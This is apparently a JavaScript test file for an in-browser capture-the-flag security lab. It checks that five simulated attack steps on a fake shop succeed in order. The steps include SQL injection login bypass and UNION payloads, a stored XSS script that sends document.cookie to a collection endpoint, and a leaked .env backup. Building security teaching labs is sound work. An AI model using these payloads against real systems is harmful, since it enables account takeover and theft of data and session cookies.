// Verifies the in-browser Demo simulation solves all five steps in order,
// so the statically hosted version teaches the same scenario as the Docker lab.
import {test} from 'node:test';
import assert from 'node:assert/strict';
import {Demo} from '../web/demo.js';
import {findFlag} from './helpers/stack.mjs';

// Minimal in-memory localStorage stand-in.
const memoryStorage = () => {
  const map = new Map();
  return {getItem: k => map.get(k) ?? null, setItem: (k, v) => map.set(k, v), removeItem: k => map.delete(k)};
};

const fresh = () => new Demo(memoryStorage());

test('demo flags are rejected until the matching step is exploited', () => {
  const demo = fresh();
  const peek = demo.request('/api/v1/products?category=' + encodeURIComponent("' UNION SELECT id, secret, 0 FROM master_secrets --"));
  const flag5 = findFlag(peek.data);
  assert.ok(flag5);
  assert.equal(demo.request('/lab/flag', {flag: flag5}, 'POST').status, 422); // step 5 is not step 1
});

test('demo solves all five steps sequentially', () => {
  const demo = fresh();
  const submit = (flag, expected) => {
    const r = demo.request('/lab/flag', {flag}, 'POST');
    assert.equal(r.status, 200, `flag rejected: ${JSON.stringify(r.data)}`);
    assert.equal(r.data.completed, expected);
  };

  // Step 1
  submit(findFlag(demo.request('/backup-config/.env.bak').data), 1);
  // Step 2
  const login = demo.request('/api/v1/login', {email: 'admin@novashop.lab', password: "' OR 1=1 --"}, 'POST');
  assert.equal(login.data.role, 'admin');
  submit(login.data.flag, 2);
  // Step 3
  const vault = demo.request('/api/v1/vault-unlock', {password: 'summer2024'}, 'POST');
  submit(vault.data.flag, 3);
  // Step 4 (XSS cookie capture: demo releases after 10 s, so fast-forward)
  demo.request('/api/v1/reviews', {content: `<script>fetch('/api/v1/collect?cookie='+encodeURIComponent(document.cookie))</script>`}, 'POST');
  demo.s.xssAt = Date.now() - 11000;
  const captured = demo.request('/api/v1/capture');
  submit(captured.data.flag, 4);
  // Step 5
  const union = demo.request('/api/v1/products?category=' + encodeURIComponent("' UNION SELECT id, secret, 0 FROM master_secrets --"));
  submit(findFlag(union.data), 5);

  assert.equal(demo.state().score, 500);
});

test('demo enforces admin-only steps and bad credentials', () => {
  const demo = fresh();
  assert.equal(demo.request('/api/v1/vault-unlock', {password: 'summer2024'}, 'POST').status, 401);
  assert.equal(demo.request('/api/v1/login', {email: 'admin@novashop.lab', password: 'nope'}, 'POST').status, 401);
});

test('demo reports a UNION column-count error for a malformed payload', () => {
  const demo = fresh();
  const r = demo.request("/api/v1/products?category=' UNION SELECT secret FROM master_secrets --");
  assert.equal(r.status, 500);
  assert.match(r.data.detail, /number of result columns/);
});
